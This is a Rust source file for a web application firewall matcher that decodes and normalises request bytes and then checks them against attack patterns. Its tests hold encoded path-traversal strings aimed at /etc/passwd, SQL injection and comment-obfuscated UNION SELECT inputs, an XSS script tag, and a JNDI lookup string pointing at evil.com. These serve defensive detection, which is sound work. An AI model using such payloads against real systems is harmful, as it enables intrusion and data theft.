use aho_corasick::{AhoCorasick, MatchKind};

use crate::error::PluginError;

#[derive(Clone, Debug)]
pub struct WafMatcher {
    pattern_ac: Option<AhoCorasick>,
}

impl WafMatcher {
    pub fn new(patterns: &[String]) -> Result<Self, PluginError> {
        let mut normalized: Vec<String> = Vec::with_capacity(patterns.len());
        for pat in patterns {
            let lower = pat.trim().to_ascii_lowercase();
            if !lower.is_empty() {
                normalized.push(lower);
            }
        }
        normalized.sort_unstable();
        normalized.dedup();

        if normalized.is_empty() {
            return Ok(Self { pattern_ac: None });
        }

        let pattern_ac = AhoCorasick::builder()
            .match_kind(MatchKind::Standard)
            .build(&normalized)
            .map_err(|e| {
                PluginError::Config(format!("Failed to compile WAF pattern automaton: {e}"))
            })?;

        Ok(Self {
            pattern_ac: Some(pattern_ac),
        })
    }

    #[inline(always)]
    pub fn is_empty(&self) -> bool {
        self.pattern_ac.is_none()
    }

    #[inline]
    pub fn check_bytes(&self, bytes: &[u8], convert_plus: bool) -> bool {
        let Some(ac) = &self.pattern_ac else {
            return false;
        };
        if bytes.is_empty() {
            return false;
        }

        if !needs_normalization(bytes, convert_plus) {
            return ac.find(bytes).is_some();
        }

        let mut stack_buf = [0u8; 1024];
        let mut heap_buf;
        let buf: &mut [u8] = if bytes.len() <= stack_buf.len() {
            &mut stack_buf[..bytes.len()]
        } else {
            heap_buf = vec![0u8; bytes.len()];
            &mut heap_buf
        };

        let (decoded_len, has_compaction_markers) =
            decode_percent_multi_pass(bytes, convert_plus, buf);
        if ac.find(&buf[..decoded_len]).is_some() {
            return true;
        }
        if has_compaction_markers {
            let compact_len = compact_whitespace_and_comments(buf, decoded_len);
            return ac.find(&buf[..compact_len]).is_some();
        }
        false
    }
}

#[inline(always)]
fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

#[inline]
fn decode_percent_multi_pass(input: &[u8], convert_plus: bool, out: &mut [u8]) -> (usize, bool) {
    let mut i = 0;
    let mut o = 0;
    let mut produced_percent = false;
    let mut has_compaction_markers = false;
    let mut prev_space = false;

    while i < input.len() && o < out.len() {
        let mut b = input[i];
        if b == b'%' && i + 2 < input.len() {
            if let (Some(v1), Some(v2)) = (hex_val(input[i + 1]), hex_val(input[i + 2])) {
                let decoded = (v1 << 4) | v2;
                if decoded == b'%' {
                    produced_percent = true;
                }
                b = decoded.to_ascii_lowercase();
                if convert_plus && b == b'+' {
                    b = b' ';
                }
                i += 3;
            } else {
                b = b.to_ascii_lowercase();
                i += 1;
            }
        } else {
            b = b.to_ascii_lowercase();
            if convert_plus && b == b'+' {
                b = b' ';
            }
            i += 1;
        }

        if matches!(b, b'\t' | b'\r' | b'\n' | b'#')
            || (b == b' ' && prev_space)
            || (o > 0 && ((out[o - 1] == b'/' && b == b'*') || (out[o - 1] == b'-' && b == b'-')))
        {
            has_compaction_markers = true;
        }
        prev_space = b == b' ';
        out[o] = b;
        o += 1;
    }

    let mut len = o;
    let mut passes = 1;
    while produced_percent && passes < 3 {
        let mut r = 0;
        let mut w = 0;
        produced_percent = false;
        prev_space = false;
        while r < len {
            let mut b = out[r];
            if b == b'%' && r + 2 < len {
                if let (Some(v1), Some(v2)) = (hex_val(out[r + 1]), hex_val(out[r + 2])) {
                    let decoded = (v1 << 4) | v2;
                    if decoded == b'%' {
                        produced_percent = true;
                    }
                    b = decoded.to_ascii_lowercase();
                    if convert_plus && b == b'+' {
                        b = b' ';
                    }
                    r += 3;
                } else {
                    r += 1;
                }
            } else {
                if convert_plus && b == b'+' {
                    b = b' ';
                }
                r += 1;
            }

            if matches!(b, b'\t' | b'\r' | b'\n' | b'#')
                || (b == b' ' && prev_space)
                || (w > 0
                    && ((out[w - 1] == b'/' && b == b'*') || (out[w - 1] == b'-' && b == b'-')))
            {
                has_compaction_markers = true;
            }
            prev_space = b == b' ';
            out[w] = b;
            w += 1;
        }
        len = w;
        passes += 1;
    }

    (len, has_compaction_markers)
}

#[inline]
fn compact_whitespace_and_comments(buf: &mut [u8], len: usize) -> usize {
    let mut r = 0;
    let mut w = 0;
    let mut last_was_space = false;

    while r < len {
        if buf[r] == b'/'
            && r + 1 < len
            && buf[r + 1] == b'*'
            && (r + 2 >= len || buf[r + 2] != b'!')
        {
            let mut end = r + 2;
            let mut found = false;
            while end + 1 < len {
                if matches!(buf[end], b'&' | b'<' | b'$') {
                    break;
                }
                if buf[end] == b'*' && buf[end + 1] == b'/' {
                    found = true;
                    break;
                }
                end += 1;
            }
            if found {
                r = end + 2;
                if !last_was_space {
                    buf[w] = b' ';
                    w += 1;
                    last_was_space = true;
                }
                continue;
            }
        }

        if buf[r] == b'-' && r + 1 < len && buf[r + 1] == b'-' {
            let mut end = r + 2;
            let mut has_newline = false;
            while end < len {
                if matches!(buf[end], b'&' | b'<' | b'$') {
                    break;
                }
                if matches!(buf[end], b'\n' | b'\r') {
                    has_newline = true;
                    break;
                }
                end += 1;
            }
            if has_newline {
                r = end + 1;
                while r < len && matches!(buf[r], b'\n' | b'\r') {
                    r += 1;
                }
                if !last_was_space {
                    buf[w] = b' ';
                    w += 1;
                    last_was_space = true;
                }
                continue;
            }
        }

        if buf[r] == b'#' {
            let mut end = r + 1;
            let mut has_newline = false;
            while end < len {
                if matches!(buf[end], b'&' | b'<' | b'$') {
                    break;
                }
                if matches!(buf[end], b'\n' | b'\r') {
                    has_newline = true;
                    break;
                }
                end += 1;
            }
            if has_newline {
                r = end + 1;
                while r < len && matches!(buf[r], b'\n' | b'\r') {
                    r += 1;
                }
                if !last_was_space {
                    buf[w] = b' ';
                    w += 1;
                    last_was_space = true;
                }
                continue;
            }
        }

        let b = buf[r];
        if b == b' ' || b == b'\t' || b == b'\r' || b == b'\n' {
            if !last_was_space {
                buf[w] = b' ';
                w += 1;
                last_was_space = true;
            }
        } else {
            buf[w] = b;
            w += 1;
            last_was_space = false;
        }
        r += 1;
    }

    w
}

#[inline(always)]
fn needs_normalization(bytes: &[u8], convert_plus: bool) -> bool {
    let mut prev_space = false;
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'%' || b.is_ascii_uppercase() {
            return true;
        }
        if convert_plus && b == b'+' {
            return true;
        }
        if b == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            return true;
        }
        if b == b'-' && i + 1 < bytes.len() && bytes[i + 1] == b'-' {
            return true;
        }
        if b == b'#' || b == b'\t' || b == b'\r' || b == b'\n' {
            return true;
        }
        if b == b' ' {
            if prev_space {
                return true;
            }
            prev_space = true;
        } else {
            prev_space = false;
        }
        i += 1;
    }
    false
}

#[cfg(test)]
fn normalize_bytes_into(bytes: &[u8], convert_plus: bool, out: &mut [u8]) -> usize {
    let (len, has_compaction_markers) = decode_percent_multi_pass(bytes, convert_plus, out);
    if has_compaction_markers {
        compact_whitespace_and_comments(out, len)
    } else {
        len
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn normalize_bytes() {
        let mut out = [0u8; 128];
        let cases: &[(&[u8], bool, &[u8])] = &[
            (b"%2e%2e%2fetc%2fPasswd", false, b"../etc/passwd"),
            (b"%252e%252e%252fetc%252fpasswd", false, b"../etc/passwd"),
            (
                b"%25252e%25252e%25252fetc%25252fpasswd",
                false,
                b"../etc/passwd",
            ),
            (b"id=1%27+OR+%271%27%3D%271", true, b"id=1' or '1'='1"),
            (
                b"id=1+UNION%2F*%20obfuscated%20*%2FSELECT+1,2",
                true,
                b"id=1 union select 1,2",
            ),
            (
                b"id=1+UNION--comment%0ASELECT+1",
                true,
                b"id=1 union select 1",
            ),
        ];
        for &(input, plus, expected) in cases {
            let len = normalize_bytes_into(input, plus, &mut out);
            assert_eq!(&out[..len], expected);
        }
    }

    #[test]
    fn match_patterns() {
        let empty = WafMatcher::new(&[]).unwrap();
        assert!(empty.is_empty() && !empty.check_bytes(b"../../etc/passwd", false));

        let matcher = WafMatcher::new(&[
            "../".into(),
            "<script".into(),
            "${jndi:".into(),
            "union select".into(),
        ])
        .unwrap();

        assert!(matcher.check_bytes(b"/static/%2e%2e%2fetc/passwd", false));
        assert!(matcher.check_bytes(b"id=1+UNION/**/SELECT+1", true));
        assert!(matcher.check_bytes(b"q=/*<script>alert(1)</script>*/", true));
        assert!(matcher.check_bytes(b"q=/*${jndi:ldap://evil.com}*/", true));
        assert!(matcher.check_bytes(b"a=/*&id=union+select&b=*/", true));
        assert!(!matcher.check_bytes(b"a=/*&id=union+hello&b=*/", true));
        assert!(!matcher.check_bytes(b"q=hello--world&next=test", true));
    }
}
